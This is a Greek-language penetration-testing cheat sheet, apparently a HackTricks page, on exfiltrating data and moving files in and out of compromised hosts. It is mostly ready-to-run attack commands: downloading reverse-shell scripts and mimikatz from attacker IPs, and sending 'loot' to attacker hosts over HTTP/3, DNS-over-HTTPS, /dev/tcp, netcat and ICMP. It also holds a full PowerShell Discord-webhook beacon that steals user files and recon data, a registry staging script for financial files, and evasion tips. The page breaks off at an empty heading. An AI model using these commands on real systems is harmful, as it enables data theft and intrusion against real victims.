# <span class="translation-source-anchor" id="exfiltration"></span>Εξαγωγή δεδομένων

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Για ένα παράδειγμα από άκρο σε άκρο που αφορά την προετοιμασία των λαφύρων στο `C:\Users\Public` και την εξαγωγή τους με το Rclone, ώστε να μιμούνται νόμιμα αντίγραφα ασφαλείας, δείτε τη ροή εργασιών παρακάτω.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Συνήθεις τομείς που βρίσκονται στη λίστα επιτρεπόμενων για εξαγωγή πληροφοριών

Επισκεφτείτε το [https://lots-project.com/](https://lots-project.com/) για να βρείτε συνήθεις τομείς που βρίσκονται στη λίστα επιτρεπόμενων και μπορούν να αξιοποιηθούν καταχρηστικά

## <span class="translation-source-anchor" id="copypaste-base64"></span>Αντιγραφή\&Επικόλληση Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Μεταφόρτωση αρχείων

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer που εκτυπώνει GET και POST (καθώς και κεφαλίδες)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Μονάδα Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Διακομιστής HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Αν οι έλεγχοι εξερχόμενης κίνησης είναι ρυθμισμένοι για επιθεώρηση της κλασικής κίνησης **TCP/443**, αλλά επιτρέπουν τη **UDP/443**, η επιβολή της χρήσης του **HTTP/3** μπορεί να μεταφέρει τη μεταφορά σε **QUIC** αντί για TLS-over-TCP. Το endpoint του επιτιθέμενου χρειάζεται εγγενή υποστήριξη HTTP/3 (για παράδειγμα, έναν reverse proxy ή ένα endpoint μεταφόρτωσης που ήδη διαφημίζει `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Μια ερευνητική εργασία του 2025 (QUIC-Exfil) διαπίστωσε ότι οι κρυπτογραφημένες κεφαλίδες του QUIC και οι δυναμικές αλλαγές διευθύνσεων μπορούν να δυσκολέψουν την ανίχνευση εξαγωγής δεδομένων σε επίπεδο τείχους προστασίας περισσότερο απ’ ό,τι τα κανάλια που βασίζονται σε TLS ή DNS, και παρουσίασε μια μέθοδο προτιμώμενης διεύθυνσης διακομιστή που συγκαλύπτει την εξαγωγή δεδομένων ως μετεγκατάσταση σύνδεσης από την πλευρά του διακομιστή.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Μεταφορτώσεις σε αποθηκευτικό χώρο αντικειμένων με προ-υπογεγραμμένα URL / μέσω ανάθεσης

Όταν μπορείτε να δημιουργήσετε ή να αποκτήσετε ένα βραχύβιο **υπογεγραμμένο URL**, το θύμα χρειάζεται μόνο έναν συνηθισμένο client HTTPS. Έτσι αποφεύγεται η εγκατάσταση SDK υπηρεσιών cloud ή διαπιστευτηρίων μεγάλης διάρκειας στο σύστημα.<sup>[[8]](#references)</sup> Μπορεί επίσης να ενσωματωθεί στην κοινή κίνηση προς αποθηκευτικούς χώρους αντικειμένων.

**Linux / macOS (προ-υπογεγραμμένο `PUT` AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 προ-υπογεγραμμένο `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Διεύθυνση URL SAS του Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Σημειώσεις:
- Τα προϋπογεγραμμένα URL / τα διακριτικά SAS συνήθως περιορίζονται ως προς τη **διαδρομή**, τη **μέθοδο HTTP** και τη **λήξη ισχύος**.<sup>[[8]](#references)[[10]](#references)</sup>
- Για το Azure Blob `Put Blob`, το `x-ms-blob-type: BlockBlob` είναι υποχρεωτικό.<sup>[[10]](#references)</sup>
- Αυτό το μοτίβο λειτουργεί καλά με `curl`, `Invoke-WebRequest` ή οποιοδήποτε προσαρμοσμένο implant μπορεί να στείλει ένα ακατέργαστο HTTPS `PUT`.

### goshs

Το [goshs](https://github.com/patrickhener/goshs) είναι ένα υποκατάστατο του `python3 -m http.server` σε ένα μόνο εκτελέσιμο αρχείο.<sup>[[4]](#references)</sup>
Υποστηρίζει αποστολή και λήψη αρχείων, WebDAV, SFTP, SMB, TLS, authentication, συνδέσμους κοινής χρήσης και λειτουργίες συνεργασίας OOB (DNS, SMTP, καταγραφή NTLM hash).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) για C2 και εξαγωγή δεδομένων

Τα webhooks είναι τελικά σημεία HTTPS μόνο για εγγραφή, τα οποία δέχονται JSON και προαιρετικά τμήματα αρχείων. Συνήθως επιτρέπονται σε αξιόπιστους τομείς SaaS και δεν απαιτούν OAuth/API keys, γεγονός που τα καθιστά χρήσιμα για beaconing και εξαγωγή δεδομένων με ελάχιστες απαιτήσεις.<sup>[[5]](#references)[[6]](#references)</sup>

Βασικές ιδέες:
- Τελικό σημείο: Το Discord χρησιμοποιεί https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data με ένα τμήμα με όνομα payload_json που περιέχει {"content":"..."} και προαιρετικά τμήματα αρχείων με όνομα file.
- Μοτίβο βρόχου χειριστή: περιοδικό beacon -> αναγνώριση καταλόγων -> στοχευμένη εξαγωγή αρχείων -> απόρριψη δεδομένων αναγνώρισης -> αναμονή. Οι HTTP 204 NoContent/200 OK επιβεβαιώνουν την παράδοση.

PoC PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Σημειώσεις:
- Παρόμοια μοτίβα ισχύουν και για άλλες πλατφόρμες συνεργασίας (Slack/Teams) που χρησιμοποιούν εισερχόμενα webhooks· προσαρμόστε ανάλογα το URL και το σχήμα JSON.
- Για DFIR τεχνουργημάτων cache του Discord Desktop και ανάκτηση μέσω webhook/API, δείτε τη σχετική σελίδα παρακάτω.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Τεχνουργήματα μητρώου ως κανάλι επιστροφής

Όταν κώδικας εκτελείται ήδη σε έναν worker build ή τεκμηρίωσης και μπορεί να πιστοποιηθεί σε ένα μητρώο πακέτων, το ίδιο το μητρώο μπορεί να χρησιμεύσει ως κανάλι επιστροφής. Στα παραδείγματα GemStuffer, ένα payload δημιούργησε ένα **νέο gem** με αρχεία απόκρισης που είχε ανακτήσει και επιχείρησε να το ανεβάσει μέσω του `/api/v1/gems` του RubyGems· ένα άλλο έγραψε την ανακτημένη απόκριση στο `README.md`, αφαίρεσε τον loader `.yardopts` και επιχείρησε να δημοσιεύσει μια **νέα έκδοση του ίδιου gem**. Αυτό διαφέρει από ένα hook κατά την εγκατάσταση και απαιτεί έγκυρα διαπιστευτήρια δημοσίευσης και εξερχόμενη πρόσβαση στο μητρώο.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Μια δεύτερη παραλλαγή χρησιμοποίησε τη **διαμόρφωση webhook του μητρώου ως αποθήκευση**, όχι ως εξερχόμενη επανάκληση. Συμπίεσε μια απόκριση με zlib, την κωδικοποίησε σε Base64 ασφαλές για URL, αφαίρεσε το padding και τη διαίρεσε σε αριθμημένα τμήματα URL έως 220 χαρακτήρες το καθένα. Με ένα κλειδί που επιτρέπεται να διαχειρίζεται webhooks, το `POST /api/v1/web_hooks` δέχεται τα `gem_name` και `url`· το `GET /api/v1/web_hooks.json` παραθέτει τα αποθηκευμένα URL για αυτόν τον λογαριασμό. Τα αριθμημένα τμήματα και ένας δείκτης τέλους επιτρέπουν σε έναν εξουσιοδοτημένο αναγνώστη να ανασυνθέσει τα δεδομένα. Ο κεντρικός υπολογιστής `example.com` του παραδείγματος ήταν απλώς ένα σύμβολο κράτησης θέσης μέσα στην αποθηκευμένη τιμή, όχι απόδειξη λειτουργικού τελικού σημείου C2 ή επιτυχούς παράδοσης.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Για την αρχική [διαδρομή εκτέλεσης του YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), το κανάλι του registry αποτελεί μόνο μια δυνατότητα μετά την εκτέλεση. Μια επιτυχής `POST` ή ένα μεταγενέστερο αναγνώσιμο artifact πρέπει να παρατηρηθεί ξεχωριστά· τα δείγματα που παρατίθενται δείχνουν κυρίως απόπειρες δημοσίευσης και εγγραφής.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Τιμές του Windows Registry για staging και επιστροφή

Με εκτέλεση κώδικα σε έναν host Windows και δικαίωμα εγγραφής σε κλειδί HKLM, τα περιεχόμενα αρχείων μπορούν να αποθηκευτούν προσωρινά σε τιμές `REG_SZ` αντί για ξεχωριστά αρχεία. Στη ροή εργασιών που αναφέρεται, το PowerShell επέλεξε έως και 40 αρχεία με βάση την επέκταση και το μέγεθος, τα κωδικοποίησε σε Base64 και αποθήκευσε την αρχική διαδρομή και το κωδικοποιημένο περιεχόμενο καθενός σε μια αριθμημένη τιμή κάτω από το `HKLM:\SOFTWARE`. Έγραψε επίσης μια τιμή καταμέτρησης. Αυτό είναι **τοπική προσωρινή αποθήκευση**, όχι εξαγωγή δεδομένων από το ίδιο το registry· η αναφορά περιγράφει ξεχωριστά αντίγραφα SMB και μια αποστολή HTTP.<sup>[[15]](#references)</sup>

Η ίδια αναφορά περιγράφει μια ξεχωριστή απόπειρα ανάκτησης διαπιστευτηρίων αντιγράφων ασφαλείας, η οποία εκτελέστηκε μέσω DCOM/CIM και χρησιμοποίησε το Remote Registry για να επιστρέψει αποτελέσματα από το `HKLM\SOFTWARE\VC31`. Η έκβασή της ήταν άγνωστη. Το συντομευμένο παράδειγμα παρακάτω παρουσιάζει το μοτίβο προσωρινής αποθήκευσης αρχείων οικονομικών στοιχείων, όχι εκείνη την προηγούμενη διαδρομή επιστροφής.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Τα ονόματα των τιμών είναι αυθαίρετα. Σε αυτό το μοτίβο, ο μετρητής αυξάνεται **πριν** από τον έλεγχο του κωδικοποιημένου μεγέθους. Το αναφερόμενο script καταστέλλει επίσης τα σφάλματα εγγραφής. Επομένως, το `FINCOUNT` καταγράφει τα αρχεία που εξετάστηκαν, όχι κατ’ ανάγκη τις τιμές που εγγράφηκαν· ελέγξτε ποιες τιμές υπάρχουν πράγματι.<sup>[[15]](#references)</sup> Για διαφορετική διαδρομή επιστροφής, δείτε την [ανάκτηση εξόδου WMI με Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (εξαγωγή δεδομένων μέσω cloud/αποθηκευτικού χώρου αντικειμένων)

Οι σύγχρονοι χειριστές συχνά **συγκεντρώνουν το υλικό τοπικά** και έπειτα χρησιμοποιούν το [Rclone](https://rclone.org/) ώστε η μεταφορά να μοιάζει με κανονική εργασία δημιουργίας αντιγράφων ασφαλείας ή συγχρονισμού. Ένα πρακτικό μοτίβο είναι:

1. Ένα κανονικό remote (`s3`, `webdav`, `drive`, `mega`, ...)
2. Ένα περιτύλιγμα `crypt`, ώστε **τα περιεχόμενα και τα ονόματα αρχείων να κρυπτογραφούνται στην πλευρά του client**
3. Ένα προαιρετικό περιτύλιγμα `chunker`, αν ο πάροχος επιβάλλει όρια μεγέθους αντικειμένων ή θέλετε μικρότερες μονάδες μεταφόρτωσης

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Σημειώσεις:
- Το `crypt` μπορεί να κρυπτογραφήσει τόσο τα περιεχόμενα όσο και τα ονόματα των αρχείων.<sup>[[3]](#references)</sup>
- Το `chunker` διαχωρίζει διαφανώς τα μεγάλα αρχεία σε τμήματα και τα επανασυνθέτει κατά τη λήψη.<sup>[[11]](#references)</sup>
- Το `rclone.conf` αποθηκεύει τα μυστικά του `crypt` σε **αποκρυμμένη** μορφή, η οποία δεν παρέχει ισχυρή προστασία των δεδομένων σε κατάσταση ηρεμίας.<sup>[[3]](#references)</sup> Για βραχύβιες λειτουργίες, προτιμήστε ένα αποκλειστικό προσωρινό config και αφαιρέστε το στη συνέχεια. Αν πρέπει να το διατηρήσετε για περισσότερο καιρό, προτιμήστε τη διαχείριση κρυπτογραφημένου config (`RCLONE_CONFIG_PASS` / `--password-command`) αντί να αφήσετε ένα απλό `rclone.conf` στον δίσκο.<sup>[[11]](#references)</sup>
- Αν ο στόχος συγχρονίζει ήδη το **OneDrive**, το **Google Drive** ή το **Dropbox**, η αντιγραφή των δεδομένων loot στον συγχρονισμένο κατάλογο μπορεί να αξιοποιήσει έναν ήδη εγκεκριμένο client, αντί να εγκαταστήσετε ένα νέο δυαδικό αρχείο μεταφοράς.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Διακομιστής FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Διακομιστής FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Διακομιστής FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Πελάτης Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Το Kali ως διακομιστής

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ή δημιουργήστε ένα κοινόχρηστο στοιχείο SMB **χρησιμοποιώντας το Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
Το [goshs](https://github.com/patrickhener/goshs) είναι μια εναλλακτική λύση ενός μόνο εκτελέσιμου αρχείου, η οποία παρέχει αρχεία μέσω SMB και συλλέγει κατακερματισμούς NTLM από πελάτες που συνδέονται.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Ο επιτιθέμενος πρέπει να έχει το SSHd σε λειτουργία.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Εάν το θύμα έχει SSH, ο εισβολέας μπορεί να προσαρτήσει έναν κατάλογο από το θύμα στον υπολογιστή του εισβολέα.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Λήψη αρχείου από το θύμα

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Μεταφόρτωση αρχείου στο θύμα

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

χάρη στον **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS μέσω HTTPS (DoH)

Αν το κλασικό DNS μέσω UDP/53 είναι θορυβώδες ή αποκλεισμένο, αλλά η εξερχόμενη κίνηση HTTPS επιτρέπεται σε μεγάλο βαθμό, το συνηθισμένο μοτίβο εξαγωγής δεδομένων μέσω ετικετών DNS μπορεί να ενσωματωθεί σε αιτήματα **DoH** προς έναν δημόσιο resolver. Διατηρήστε κάθε ετικέτα πολύ μικρότερη από το όριο των 63 byte του DNS και χρησιμοποιήστε ένα αλφάβητο ασφαλές για DNS, όπως το Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Στον authoritative DNS server για το `exf.attacker.tld`, ταξινομήστε τα queries με βάση το αριθμητικό πρόθεμα και ανασυνθέστε το Base32 stream. Έτσι, η μεταφορά παραμένει εντός του HTTPS προς τον resolver αντί να χρησιμοποιεί το κλασικό DNS μέσω UDP/53.<sup>[[2]](#references)</sup>

Για εργαλεία πλήρους αμφίδρομης σήραγγας DNS (`iodine`, `dnscat2` κ.λπ.), ανατρέξτε στη [σελίδα για τη διοχέτευση](tunneling-and-port-forwarding.md).

## **SMTP**

Αν μπορείτε να στείλετε δεδομένα σε έναν SMTP server, μπορείτε να δημιουργήσετε έναν SMTP για να λαμβάνετε τα δεδομένα με python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

Το [goshs](https://github.com/patrickhener/goshs) μπορεί να θέσει γρήγορα σε λειτουργία έναν διακομιστή SMTP για να συλλαμβάνει email callbacks σε σενάρια εξαγωγής δεδομένων OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Τα email που λαμβάνονται και οι callbacks εμφανίζονται απευθείας στην έξοδο του τερματικού.
Μπορεί να συνδυαστεί με τον διακομιστή callback DNS για πλήρη κάλυψη OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Από προεπιλογή στα XP και 2003 (σε άλλα πρέπει να προστεθεί ρητά κατά την εγκατάσταση)

Στο Kali, **εκκινήστε τον διακομιστή TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Διακομιστής TFTP σε Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Στο **θύμα**, συνδεθείτε στον διακομιστή Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Κατεβάστε ένα αρχείο με μία εντολή PHP σε μία γραμμή:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Θύμα**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

